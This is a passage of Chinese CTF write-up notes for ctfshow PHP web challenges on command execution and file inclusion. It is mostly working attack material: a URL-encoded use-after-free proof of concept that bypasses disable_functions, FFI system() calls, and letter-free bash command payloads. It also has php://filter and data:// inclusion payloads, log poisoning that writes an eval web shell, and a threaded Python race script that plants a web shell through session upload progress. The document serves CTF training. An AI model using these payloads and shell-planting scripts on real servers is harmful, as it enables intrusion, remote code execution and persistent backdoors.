AAAAAAAAAAAAAAAAAA%27%29%3B%0A%20%20%20%20%20%20%20%20%24vuln%20%3D%20new%20Vuln%28%29%3B%0A%20%20%20%20%20%20%20%20%24vuln-%3Ea%20%3D%20%24arg%3B%0A%20%20%20%20%7D%0A%0A%20%20%20%20if%28stristr%28PHP_OS%2C%20%27WIN%27%29%29%20%7B%0A%20%20%20%20%20%20%20%20die%28%27This%20PoC%20is%20for%20%2Anix%20systems%20only.%27%29%3B%0A%20%20%20%20%7D%0A%0A%20%20%20%20%24n_alloc%20%3D%2010%3B%0A%20%20%20%20%24contiguous%20%3D%20%5B%5D%3B%0A%20%20%20%20for%28%24i%20%3D%200%3B%20%24i%20%3C%20%24n_alloc%3B%20%24i%2B%2B%29%0A%20%20%20%20%20%20%20%20%24contiguous%5B%5D%20%3D%20str_shuffle%28%27AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA%27%29%3B%0A%0A%20%20%20%20trigger_uaf%28%27x%27%29%3B%0A%20%20%20%20%24abc%20%3D%20%24backtrace%5B1%5D%5B%27args%27%5D%5B0%5D%3B%0A%0A%20%20%20%20%24helper%20%3D%20new%20Helper%3B%0A%20%20%20%20%24helper-%3Eb%20%3D%20function%20%28%24x%29%20%7B%20%7D%3B%0A%0A%20%20%20%20if%28strlen%28%24abc%29%20%3D%3D%2079%20%7C%7C%20strlen%28%24abc%29%20%3D%3D%200%29%20%7B%0A%20%20%20%20%20%20%20%20die%28%22UAF%20failed%22%29%3B%0A%20%20%20%20%7D%0A%0A%20%20%20%20%24closure_handlers%20%3D%20str2ptr%28%24abc%2C%200%29%3B%0A%20%20%20%20%24php_heap%20%3D%20str2ptr%28%24abc%2C%200x58%29%3B%0A%20%20%20%20%24abc_addr%20%3D%20%24php_heap%20-%200xc8%3B%0A%0A%20%20%20%20write%28%24abc%2C%200x60%2C%202%29%3B%0A%20%20%20%20write%28%24abc%2C%200x70%2C%206%29%3B%0A%0A%20%20%20%20write%28%24abc%2C%200x10%2C%20%24abc_addr%20%2B%200x60%29%3B%0A%20%20%20%20write%28%24abc%2C%200x18%2C%200xa%29%3B%0A%0A%20%20%20%20%24closure_obj%20%3D%20str2ptr%28%24abc%2C%200x20%29%3B%0A%0A%20%20%20%20%24binary_leak%20%3D%20leak%28%24closure_handlers%2C%208%29%3B%0A%20%20%20%20if%28%21%28%24base%20%3D%20get_binary_base%28%24binary_leak%29%29%29%20%7B%0A%20%20%20%20%20%20%20%20die%28%22Couldn%27t%20determine%20binary%20base%20address%22%29%3B%0A%20%20%20%20%7D%0A%0A%20%20%20%20if%28%21%28%24elf%20%3D%20parse_elf%28%24base%29%29%29%20%7B%0A%20%20%20%20%20%20%20%20die%28%22Couldn%27t%20parse%20ELF%20header%22%29%3B%0A%20%20%20%20%7D%0A%0A%20%20%20%20if%28%21%28%24basic_funcs%20%3D%20get_basic_funcs%28%24base%2C%20%24elf%29%29%29%20%7B%0A%20%20%20%20%20%20%20%20die%28%22Couldn%27t%20get%20basic_functions%20address%22%29%3B%0A%20%20%20%20%7D%0A%0A%20%20%20%20if%28%21%28%24zif_system%20%3D%20get_system%28%24basic_funcs%29%29%29%20%7B%0A%20%20%20%20%20%20%20%20die%28%22Couldn%27t%20get%20zif_system%20address%22%29%3B%0A%20%20%20%20%7D%0A%0A%0A%20%20%20%20%24fake_obj_offset%20%3D%200xd0%3B%0A%20%20%20%20for%28%24i%20%3D%200%3B%20%24i%20%3C%200x110%3B%20%24i%20%2B%3D%208%29%20%7B%0A%20%20%20%20%20%20%20%20write%28%24abc%2C%20%24fake_obj_offset%20%2B%20%24i%2C%20leak%28%24closure_obj%2C%20%24i%29%29%3B%0A%20%20%20%20%7D%0A%0A%20%20%20%20write%28%24abc%2C%200x20%2C%20%24abc_addr%20%2B%20%24fake_obj_offset%29%3B%0A%20%20%20%20write%28%24abc%2C%200xd0%20%2B%200x38%2C%201%2C%204%29%3B%0A%20%20%20%20write%28%24abc%2C%200xd0%20%2B%200x68%2C%20%24zif_system%29%3B%0A%0A%20%20%20%20%28%24helper-%3Eb%29%28%24cmd%29%3B%0A%20%20%20%20exit%28%29%3B%0A%7D%0A%0Actfshow%28%22cat%20%2Fflag0.txt%22%29%3Bob_end_flush%28%29%3B%0A%3F%3E

```

[绕过Disable Functions来搞事情 - FreeBuf网络安全行业门户](https://www.freebuf.com/articles/network/263540.html)



### web73



```
c=var_export(scandir("../../../"));exit();
发现
flagc.txt

c=readgzfile("/flagc.txt");exit();

```



### web74

禁用scandir列目录

```
?><?php     $a=new DirectoryIterator("glob:///*");foreach($a as $f){echo($f->__toString().' ');}exit(0);?>

发现flagx.txt

c=readgzfile("/flagxtxt");exit();


```

### web75



```
?><?php     $a=new DirectoryIterator("glob:///*");foreach($a as $f){echo($f->__toString().' ');}exit(0);?>
发现flag36.txt

c=readgzfile("/flagxtxt");exit();

c=readgzfile("/flag36.txt");exit();
提示没权限，试试uaf

提示uaf failed(得知是禁用了strlen())

参考wp
c=
try {
    $dbh = new PDO('mysql:host=localhost;dbname=ctftraining', 'root', 'root');

    foreach ($dbh->query('select load_file("/flag36d.txt")') as $row) {
        echo ($row[0]) . "|";
    }
    $dbh = null;
} catch (PDOException $e) {
    echo $e->getMessage();
    exit(0);
}
exit(0);



$conn = mysqli_connect("127.0.0.1", "root", "root", "information_schema"); $sql = "select load_file('/flag36.txt') as a"; $row = mysqli_query($conn, $sql); while($result=mysqli_fetch_array($row)){ echo $result['a']; } exit();

通过root权限的sql来使用,这里删掉连接的数据库名也是可以的

$dsn = "mysql:host=localhost;dbname=information_schema";
$db = new PDO($dsn, 'root', 'root');
$rs = $db->query("select group_concat(SCHEMA_NAME) from SCHEMATA");
foreach($rs as $row){
        echo($row[0])."|"; 
}exit();
查数据库


```

### web76



```
?><?php     $a=new DirectoryIterator("glob:///*");foreach($a as $f){echo($f->__toString().' ');}exit(0);?>
发现
flag36d.txt
mysql读取文件同web75
```



### web77 php7.4+ ffi



```
?><?php     $a=new DirectoryIterator("glob:///*");foreach($a as $f){echo($f->__toString().' ');}exit(0);?>
发现flag36x.txt
mysql连接失败
这题利用FFI扩展用C语言（？）执行命令，绕过open_basedir 限制。（只限制了PHP的访问目录，不关C语言的事情）

FFI：php7.4以上才有，是PHP的一个扩展。提供了一种在纯PHP中编写PHP扩展和对C库的绑定的方法。

参考文章：
https://zhuanlan.zhihu.com/p/119129348
https://www.php.net/manual/zh/ffi.cdef.php
https://www.php.cn/php-weizijiaocheng-415807.html
————————————————

                            版权声明：本文为博主原创文章，遵循 CC 4.0 BY-SA 版权协议，转载请附上原文出处链接和本声明。
                        
原文链接：https://blog.csdn.net/Jayjay___/article/details/132331267


$ffi = FFI::cdef("int system(const char *command);");
$a='/readflag > 1.txt';
$ffi->system($a);


c=$ffi = FFI::cdef("int system(char* command);");$ffi ->system("id > a.txt");exit();
执行命令

c=$ffi = FFI::cdef("int system(char* command);");$ffi ->system("/readflag > a1.txt");exit();

这里试了一下要执行readflag文件才有读取flag36x.txt文件权限，直接读取不行的，有ffi之后我们也可以尝试写shell，使用蚁剑功能进行操作


```



### web118 黑盒测试无数字小写字母






```
没头绪思密达
参考wp

!
"
$
%
&
'
(
)
*
+
,
-
.
/
0
1
2
3
4
5
6
7
8
9
:
;
<
=
>
?
@
A
B
C
D
E
F
G
H
I
J
K
L
M
N
O
P
Q
R
S
T
U
V
W
X
Y
Z
[
\
]
^
_
`
a
b
c
d
e
f
g
h
i
j
k
l
m
n
o
p
q
r
s
t
u
v
w
x
y
z
{
|
}
~

黑盒测试可用字符


fuzz一下发现可以用大写字母A-Z和${}~.?:

# echo ${PWD} 
/root

# echo ${PWD:0:1}      #表示从0下标开始的第一个字符
/           

# echo ${PWD:~0:1}      #从结尾开始往前的第一个字符
t

# echo ${PWD:~0}      
t

# echo ${PWD:~A}       #所以字母和0具有同样作用             
t

# echo ${PATH}
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
1
2
3
4
5
6
7
8
9
10
11
12
13
14
15
16
17
//利用系统变量构造nl命令
${PATH:~A}${PWD:~A}$IFS????.???

${PATH:${#HOME}:${#SHLVL}}${PATH:${#RANDOM}:${#SHLVL}} ?${PATH:${#RANDOM}:${#SHLVL}}??.???
//可能需要多执行几次
${PATH:~A}${PWD:~A}是nl
echo ${PWD::1} 不填默认为0

————————————————

                            不允许转载
                        
原文链接：https://blog.csdn.net/weixin_46081055/article/details/121721209
参考wp

```

### web119利用${}大写字母构造/和数字



参考wp



```
<A;${HOME::$?}???${HOME::$?}????${RANDOM::$?}? ????.???
<A;echo $? $?值为1
0 {#} ${??}
1 ${#SHLVL}=1 ${##} ${#?}
2 ${PHP_VERSION:~A} //是7.3.22，所以2可以用${PHP_VERSION:~A}代替，不准
3 ${#IFS}=3。（linux下是3，mac里是4） //这里是3或者还是4说不定，我kail linux下面还是4，还是以4为准
4,5 4或者5：${#RANDOM}返回的值大多数是4和5，其中5的概率多一些
${#RANDOM::1} 可以表示任何
${PWD} ：/var/www/html
${USER} ：www-data
${HOME} ：当前用户的主目录
/：${PWD::${#SHLVL}}
a：${USER:~A}
t：${USER:~${#SHLVL}:${#SHLVL}}
l ${PWD:~A}
/bin/base64 flag.php
${PWD::${##}}???${PWD::${##}}?????${#RANDOM} ????.???

${PWD::${#SHLVL}}???${PWD::${#SHLVL}}?????${#RANDOM} ????.???

/bin/cat flag.php
${PWD::${#SHLVL}}???${PWD::${#SHLVL}}?${USER:~A}? ??${USER:~A}?.???

${PWD::${#SHLVL}}???${PWD::${#SHLVL}}??${USER:~${#SHLVL}:${#SHLVL}} ????.???


禁用了SHLVL，只能截取PWD第四个字符串了，截取出来是r，/bin/rev效果和tac类似，输出结果再到python里边[::-1]一下就行了 构造/???/r?? ????.??? 即: 
${PWD::${##}}???${PWD::${##}}${PWD:${#IFS}:${##}}?? ????.???


/bin/cat flag.php同理

h ${SHELL:~A}




ctfshow的环境变量


PHP_EXTRA_CONFIGURE_ARGS=--enable-fpm --with-fpm-user=www-data --with-fpm-group=www-data --disable-cgi
USER=www-data
HOSTNAME=21a31a5931af
PHP_INI_DIR=/usr/local/etc/php
${PHP_INI_DIR:${#IFS}:${##}}
${PHP_INI_DIR::${##}}???${PHP_INI_DIR::${##}}${PHP_INI_DIR:${#IFS}:${##}}?? ????.???

SHLVL=2
HOME=/home/www-data
PHP_LDFLAGS=-Wl,-O1 -Wl,--hash-style=both -pie
PHP_CFLAGS=-fstack-protector-strong -fpic -fpie -O2 -D_LARGEFILE_SOURCE -D_FILE_OFFSET_BITS=64
PHP_MD5=
PHP_VERSION=7.3.11
GPG_KEYS=CBAF69F173A0FEA4B537F470D66C9593118BCCB6 F38252826ACD957EF380D39F2F7956BC5DA04B5D
PHP_CPPFLAGS=-fstack-protector-strong -fpic -fpie -O2 -D_LARGEFILE_SOURCE -D_FILE_OFFSET_BITS=64
PHP_ASC_URL=https://www.php.net/get/php-7.3.11.tar.xz.asc/from/this/mirror
PHP_URL=https://www.php.net/get/php-7.3.11.tar.xz/from/this/mirror
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
PHPIZE_DEPS=autoconf 		dpkg-dev dpkg 		file 		g++ 		gcc 		libc-dev 		make 		pkgconf 		re2c
PWD=/var/www/html
PHP_SHA256=657cf6464bac28e9490c59c07a2cf7bb76c200f09cfadf6e44ea64e95fa01021
FLAG=not_flag


```



### web120



```php
<?php
error_reporting(0);
highlight_file(__FILE__);
if(isset($_POST['code'])){
    $code=$_POST['code'];
    if(!preg_match('/\x09|\x0a|[a-z]|[0-9]|PATH|BASH|HOME|\/|\(|\)|\[|\]|\\\\|\+|\-|\!|\=|\^|\*|\x26|\%|\<|\>|\'|\"|\`|\||\,/', $code)){    
        if(strlen($code)>65){
            echo '<div align="center">'.'you are so long , I dont like '.'</div>';
        }
        else{
        echo '<div align="center">'.system($code).'</div>';
        }
    }
    else{
     echo '<div align="center">evil input</div>';
    }
}

?>
```



```
${PWD::${#SHLVL}}???${PWD::${#SHLVL}}?${USER:~A}? ??${USER:~A}?.??? // cat

${PWD::${#SHLVL}}???${PWD::${#SHLVL}}?????${#RANDOM} ????.??? // base64


```



### web121

```php

<?php
error_reporting(0);
highlight_file(__FILE__);
if(isset($_POST['code'])){
    $code=$_POST['code'];
    if(!preg_match('/\x09|\x0a|[a-z]|[0-9]|FLAG|PATH|BASH|HOME|HISTIGNORE|HISTFILESIZE|HISTFILE|HISTCMD|USER|TERM|HOSTNAME|HOSTTYPE|MACHTYPE|PPID|SHLVL|FUNCNAME|\/|\(|\)|\[|\]|\\\\|\+|\-|_|~|\!|\=|\^|\*|\x26|\%|\<|\>|\'|\"|\`|\||\,/', $code)){    
        if(strlen($code)>65){
            echo '<div align="center">'.'you are so long , I dont like '.'</div>';
        }
        else{
        echo '<div align="center">'.system($code).'</div>';
        }
    }
    else{
     echo '<div align="center">evil input</div>';
    }
}

?>



```



```
禁用了SHLVL

${##}替换

${PWD::${##}}???${PWD::${##}}?????${#RANDOM} ????.???

存在概率问题，可能要多执行几次


```



### web122

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
if(isset($_POST['code'])){
    $code=$_POST['code'];
    if(!preg_match('/\x09|\x0a|[a-z]|[0-9]|FLAG|PATH|BASH|PWD|HISTIGNORE|HISTFILESIZE|HISTFILE|HISTCMD|USER|TERM|HOSTNAME|HOSTTYPE|MACHTYPE|PPID|SHLVL|FUNCNAME|\/|\(|\)|\[|\]|\\\\|\+|\-|_|~|\!|\=|\^|\*|\x26|#|%|\>|\'|\"|\`|\||\,/', $code)){    
        if(strlen($code)>65){
            echo '<div align="center">'.'you are so long , I dont like '.'</div>';
        }
        else{
        echo '<div align="center">'.system($code).'</div>';
        }
    }
    else{
     echo '<div align="center">evil input</div>';
    }
}

?>

```



```
构造错误命令，使$?的结果为1，代替${##}来分割，可以用命令<A然后下一条命令中的$?就等价于1了，因此可以构造/bin/base64 flag.php => /???/????6? ????.??? => <A;${HOME::$?}???${HOME::$?}????${RANDOM::$?}? ????.??? 要多试几次，长度较长的那个包里边包含正确结果


<A;${HOME::$?}???${HOME::$?}????${RANDOM::$?}? ????.???

<A;将$?构造为1
```



### web124



```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: 收集自网络
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-10-06 14:04:45

*/

error_reporting(0);
//听说你很喜欢数学，不知道你是否爱它胜过爱flag
if(!isset($_GET['c'])){
    show_source(__FILE__);
}else{
    //例子 c=20-1
    $content = $_GET['c'];
    if (strlen($content) >= 80) {
        die("太长了不会算");
    }
    $blacklist = [' ', '\t', '\r', '\n','\'', '"', '`', '\[', '\]'];
    foreach ($blacklist as $blackitem) {
        if (preg_match('/' . $blackitem . '/m', $content)) {
            die("请不要输入奇奇怪怪的字符");
        }
    }
    //常用数学函数http://www.w3school.com.cn/php/php_ref_math.asp
    $whitelist = ['abs', 'acos', 'acosh', 'asin', 'asinh', 'atan2', 'atan', 'atanh', 'base_convert', 'bindec', 'ceil', 'cos', 'cosh', 'decbin', 'dechex', 'decoct', 'deg2rad', 'exp', 'expm1', 'floor', 'fmod', 'getrandmax', 'hexdec', 'hypot', 'is_finite', 'is_infinite', 'is_nan', 'lcg_value', 'log10', 'log1p', 'log', 'max', 'min', 'mt_getrandmax', 'mt_rand', 'mt_srand', 'octdec', 'pi', 'pow', 'rad2deg', 'rand', 'round', 'sin', 'sinh', 'sqrt', 'srand', 'tan', 'tanh'];
    preg_match_all('/[a-zA-Z_\x7f-\xff][a-zA-Z_0-9\x7f-\xff]*/', $content, $used_funcs);  
    foreach ($used_funcs[0] as $func) {
        if (!in_array($func, $whitelist)) {
            die("请不要输入奇奇怪怪的函数");
        }
    }
    //帮你算出答案
    eval('echo '.$content.';');
}
```



```
太抽象了哥们，看了wp大概自己再照着写一遍
题目大概思路，存在白名单函数的检查，这里存在正则/[a-zA-Z_\x7f-\xff][a-zA-Z_0-9\x7f-\xff]*/
也就是说只要是传入c的字母开头的参数都会被检测是否在白名单，我们需要利用白名单内的函数构造函数绕过。

base_convert('string',36,10),base_convert('10进制',10,36) 可以实现string到10进制，10进制到string的转换 //这里是string应该是小写字母和数字，大写字母会被视作小写字母，字符会被吞掉

PHP hex2bin() 函数  把十六进制值转换为 ASCII 字符：
<?php
echo hex2bin("48656c6c6f20576f726c6421");
?>
以上代码的输出：Hello World!

dechex 用于将十进制数转换为十六进制数，base_convert也可以

hex2bin转换16进制数为字符串，但是由于16进制数带有字母无法过白名单需要配合dechex使用

传入代码


$a = hex2bin(dechex('1598506324'));$$a{1}($$a{2});
其中1598506324是_GET转16进制再转10进制的结果

再利用base_convert构造hex2bin:base_convert('37907361743',10,36)，注意注意这里变量名$a也属于不在白名单里面了所以换一个.

得到最终code: $cos=base_convert('37907361743',10,36)(dechex('1598506324'));$$cos{1}($$cos{2});

最终payload: /?c=$cos=base_convert('37907361743',10,36)(dechex('1598506324'));$$cos{1}($$cos{2});&1=system&2=ls
字数超了，看了wp这里可以去除''

最终payload: /?c=$cos=base_convert(37907361743,10,36)(dechex(1598506324));$$cos{1}($$cos{2});&1=system&2=ls
```

end

## 文件包含

fuzz payload

```
php://filter/read=convert.base64-encode/resource=flag.php
php://filter/convert.base64-encode/resource=flag.php
/var/log/nginx/access.log
ua头文件包含写shell User-Agent: <?php file_put_contents("ink.php", '<?php eval($_POST["cmd"]); ?>'); ?> //有时候不行，文件没读写权限
data://text/plain;base64,PD9waHAgZXZhbCgkX0dFVFsxXSk7
data://text/plain,<?php system('ls');?> 
data://text/plain,<?system('ls');?> 
/php|\~|\!|\@|\#|\\$|\%|\^|\&|\*|\(|\)|\-|\_|\+|\=|\./i

POST /?file=Php://input HTTP/1.1
<?Php system("ls");?>
```

PHP过滤器会再次进行一次url解码，所以有waf 的时候，可以url二次编码绕过

```
file=php://filter/********/resource=./phpinfo.php  这样可以，  convert.base64-convert 这部分二次编码可以
但是 filter  和 resource  不能够进行url二次编码，
所以说的过滤器会进行二次url编码，也只是针对中间的那一部分，
```



```
php://filter/resource=file.txt
php://filter/convert.base64-encode/resource=index.php
php://filter/convert.iconv.UCS-2LE.UCS-2BE|convert.iconv.UCS-2BE.UCS-2LE/resource=flag.php
php://filter/string.rot13/resource=flag.php
php://filter/string.toupper/resource=flag.php
php://filter/string.tolower/resource=flag.php
php://filter/string.strip_tags/resource=flag.php
php://filter/convert.base64-encode/resource=flag.php
php://filter/convert.quoted-printable-encode/resource=flag.php
php://filter/convert.iconv.UCS-2LE.UCS-2BE/resource=2.php
php://filter/zlib.deflate/resource=flag.php
php://filter/zlib.deflate|zlib.inflate/resource=flag.php
php://filter/bzip2.compress|bzip2.decompress/resource=flag.php
```

convert.iconv.*
这个过滤器需要 php 支持 iconv，而 iconv 是默认编译的。使用convert.iconv.*过滤器等同于用iconv()函数处理所有的流数据。（好像7.3之后就废弃了？）

使用方法：

convert.iconv.<input-encoding>.<output-encoding> 
or 
convert.iconv.<input-encoding>/<output-encoding>

`<input-encoding>和<output-encoding>` 就是编码方式，有如下几种;

```
UCS-4*
UCS-4BE
UCS-4LE*
UCS-2
UCS-2BE
UCS-2LE
UTF-32*
UTF-32BE*
UTF-32LE*
UTF-16*
UTF-16BE*
UTF-16LE*
UTF-7
UTF7-IMAP
UTF-8*
ASCII*

```



### web78

```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 10:52:43
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-16 10:54:20
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


if(isset($_GET['file'])){
    $file = $_GET['file'];
    include($file);
}else{
    highlight_file(__FILE__);
}
```







### web79

```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:10:14
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-16 11:12:38
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```



```
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCdscycpOw==
```



### web80

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-16 11:26:29
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    $file = str_replace("data", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```

过滤了data



```
PHP://input phP也可以，不区分大小写
```



```
用ua头
<?php eval($_GET[2]);?> //这里用""包裹变量似乎存在问题

/var/log/nginx/access.log

```

### web81

```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-16 15:51:31
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    $file = str_replace("data", "???", $file);
    $file = str_replace(":", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```

协议是不行了，使用日志文件包含

```
<?php file_put_contents('ink.php', '<?php eval($_GET[2]); ?>'); ?>
?file=/var/log/nginx/access.log
ink.php?2=system("tac%20fl0g.php");

```

### web82~web86

```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-16 19:34:45
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    $file = str_replace("data", "???", $file);
    $file = str_replace(":", "???", $file);
    $file = str_replace(".", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```



不会思密达参考wp

```
import requests
import io
import threading


url='http://b04c7980-d374-4c39-9ebc-a612708262c8.challenge.ctf.show/'
sessionid='ctfshow'
data={
	"1":"file_put_contents('/var/www/html/muma.php','<?php eval($_POST[a]);?>');"
}  

'''
post 传递内容可在网站目录下写入一句话木马。
根据资料，内容暂存在 /tmp/ 目录下 sess_sessionid 文件。
sessionid 可控，所以这里即 /tmp/sess_ctfshow。
这样一旦访问成功，就说明木马植入了
'''


# /tmp/sess_sessionid 中写入一句话木马。
def write(session):  
	fileBytes = io.BytesIO(b'a'*1024*50)
	while True:
		response=session.post(
			url,
			data={
			'PHP_SESSION_UPLOAD_PROGRESS':'<?php eval($_POST[1]);?>'
			},
			cookies={
			'PHPSESSID':sessionid
			},
			files={
			'file':('ctfshow.jpg',fileBytes)
			}
			)


# 访问 /tmp/sess_sessionid，post 传递信息，保存新木马。
def read(session):
	while True:
		response=session.post(
			url+'?file=/tmp/sess_'+sessionid,
	        data=data,
			cookies={
			'PHPSESSID':sessionid
			}
			)
		# 访问木马文件，如果访问到了就代表竞争成功
		resposne2=session.get(url+'muma.php')
		if resposne2.status_code==200:
			print('++++++done++++++')
		else:
			print(resposne2.status_code)

if __name__ == '__main__':

	evnet=threading.Event()
	# 写入和访问分别设置 5 个线程。
	with requests.session() as session:
		for i in range(5):
			threading.Thread(target=write,args=(session,)).start()
		for i in range(5):
			threading.Thread(target=read,args=(session,)).start()

	evnet.set()

```





### web87 file_put_contents总结



```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-16 21:57:55
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

if(isset($_GET['file'])){
    $file = $_GET['file'];
    $content = $_POST['content'];
    $file = str_replace("php", "???", $file);
    $file = str_replace("data", "???", $file);
    $file = str_replace(":", "???", $file);
    $file = str_replace(".", "???", $file);
    file_put_contents(urldecode($file), "<?php die('大佬别秀了');?>".$content);

    
}else{
    highlight_file(__FILE__);
}
```



参考https://xz.aliyun.com/t/8163

很好的文章

```
这里我们的思路一般是想要将杂糅或者死亡代码分解掉；这里思路基本上都是利用php伪协议filter，结合编码或者相应的过滤器进行绕过；其原理不外乎是将死亡或者杂糅代码分解成php无法识别的代码；
```



```
!!!!!! 踩坑 >的base64编码是+ 所以burp提交的时候会把他当作空格，所以尽量使用;结尾的php base64代码
```



总结

```
base64编码时候是将4个字节转换为3个字节

file_put_contents($filename,"<?php exit();".$content);

1.base64绕过
$filename='php://filter/convert.base64-decode/resource=i.php';
$content = 'PD9waHAgcGhwaW5mbygpOz'; //添加a是因为phpexit是7字节，拼凑8字节 eval 1

2.rot13
$filename='php://filter/string.rot13/resource=s1mple.php';
$content = '<?cuc riny($_TRG[1]);';

3. .htaccess的预包含利用
$filename=php://filter/write=string.strip_tags/resource=.htaccess
$content=?>php_value%20auto_prepend_file%20G:\s1mple.php

但是这种方法也是具有一定的局限性，首先我们需要知道flag文件的位置，和文件的名字，一般的比赛中可以盲猜 flag.php flag /flag /flag.php 等等；另外还有个很大的问题是，string.strip_tags过滤器只是可以在php5的环境下顺利的使用，如果题目环境是在php7.3.0以上的环境下，则会发生段错误。导致写不进去；根本来说是php7.3.0中废弃了string.strip_tags这个过滤器；
// php://filter/string.strip_tags 是 PHP 中的一种输入输出过滤器（Filter），可以用于从输入流或写入到输出流的数据中删除 HTML 和 PHP 标记。
4. 过滤器编码组合拳
php7.3.0以上的环境下会发生段错误
$filename='php://filter/string.strip_tags|convert.base64-decode/resource=s1mple.php'
$content='?>PD9waHAgcGhwaW5mbygpOz'

$filename=php://filter/zlib.deflate|string.tolower|zlib.inflate|/resource=s1mple.php
$content=php://filter/zlib.deflate|string.tolower|zlib.inflate|?><?php%0dphpinfo();?>/resource=s1mple.php

2.
file_put_contents($a,"<?php exit();".$a);

1.
$a = php://filter/write=string.rot13|<?cuc cucvasb();?>|/resource=Cyc1e.php
//没有开启短标签

2.
#echo iconv("UCS-2LE","UCS-2BE",'<?php phpinfo();?>'); //要确保''内的字符是2的倍数才能编码
?<hp phpipfn(o;)>?

$a='php://filter//convert.iconv.UCS-2LE.UCS-2BE|?<hp phpipfn(o;)>?/resource=Cyc1e.php';
//要确保?<hp phpipfn(o;)>?前的字数是2的倍数
echo iconv("UCS-4LE","UCS-4BE",'aa<?php phpinfo();?>'); //要确保要确保''内的字符是4的倍数才能编码
?<aa phpiphp(ofn>?;)

$a='php://filter//convert.iconv.UCS-4LE.UCS-4BE|xxx?<aa phpiphp(ofn>?;)/resource=Cyc1e.php';

由于是4位一反转，所以需要保证?<aa phpiphp(ofn>?;)之前字符个数是4的倍数，所以需要补3个字符

4.组合拳

$a = 'php://filter/write=convert.iconv.UCS-2LE.UCS-2BE|string.rot13|x?<uc cucvcsa(b;)>?/resource=Cyc1e.php'; #同样需要补位，这里补了一个x

$a='php://filter/convert.iconv.utf-8.utf-7|convert.base64-decode|AAPD9waHAgcGhwaW5mbygpOz8+/resource=Cyc1e.php'; #base64编码前补了AA，原理一样，补齐位数

$a = 'php://filter/write=string.strip_tags|convert.base64-decode/resource=?>PD9waHAgcGhwaW5mbygpOz8+.php'; //不支持windows

$a = 'php://filter/write=string.strip_tags|convert.base64-decode/resource=?>PD9waHAgcGhwaW5mbygpOz8+/../Cyc1e.php';

php://filter/write=PD9waHAgQGV2YWwoJF9QT1NUWydhJ10pOz8+|convert.iconv.utf-8.utf-7|convert.base64-decode/resource=s1mple.php

3.file_put_contents($filename,$content . "\nxxxxxx");

1.

$filename=php://filter/write=string.strip_tags/resource=.htaccess
$content=php_value%20auto_prepend_file%20G:\s1mple.php%23\

```

参考文章

[关于file_put_contents的一些小测试 | Cyc1e's Blog (cyc1e183.github.io)](https://cyc1e183.github.io/2020/04/03/关于file_put_contents的一些小测试/)

[-------已搬运------php://filter 绕过死亡file_put_content() base64 的编码小trick_file_put_content base64-CSDN博客](https://blog.csdn.net/Zero_Adam/article/details/116170568)

[file_put_content和死亡·杂糅代码之缘 - 先知社区 (aliyun.com)](https://xz.aliyun.com/t/8163?time__1311=n4%2BxuDgDBDyGKAKD%3DD7Dl1oQ3wxmx0Koq%2B5Px#toc-9)



base64的方法本地测试成功，但这里服务器不知道为什么不可以.



用它官方的payload都不行，hh,浪费我好久时间。



说一下几个点，网上默认的urlencode不会对字母数字加密，这里使用burpsuite自带的模块加密




这里对于file参数需要二次url编码，其实没有题目中urldecode参数也是可以二次url编码来绕过一些关键字的。



### web88

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-17 02:27:25
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

 */
if(isset($_GET['file'])){
    $file = $_GET['file'];
    if(preg_match("/php|\~|\!|\@|\#|\\$|\%|\^|\&|\*|\(|\)|\-|\_|\+|\=|\./i", $file)){
        die("error");
    }
    include($file);
}else{
    highlight_file(__FILE__);
}
```



```
data://text/plain;base64,PD9waHAgZXZhbCgkX0dFVFsnY21kJ10pO3BocGluZm8oKTskX0dFVDs/PjEx&cmd=system('tac+fl0g.php');

主要是data协议构造base64的时候必须要求不含=和+号，多试几次构造一下，在结尾?>后添加字符消除=


data://text/plain;base64,PD9waHAgZXZhbCgkX0dFVFsxXSk7
```



### web116



访问给了个视频

不会，看看wp




binwalk 发现png



 

```

apt-get install foremost

foremost sx.mp4即可自动分离文件
```










### web117

```
<?php

/*
# -*- coding: utf-8 -*-
# @Author: yu22x
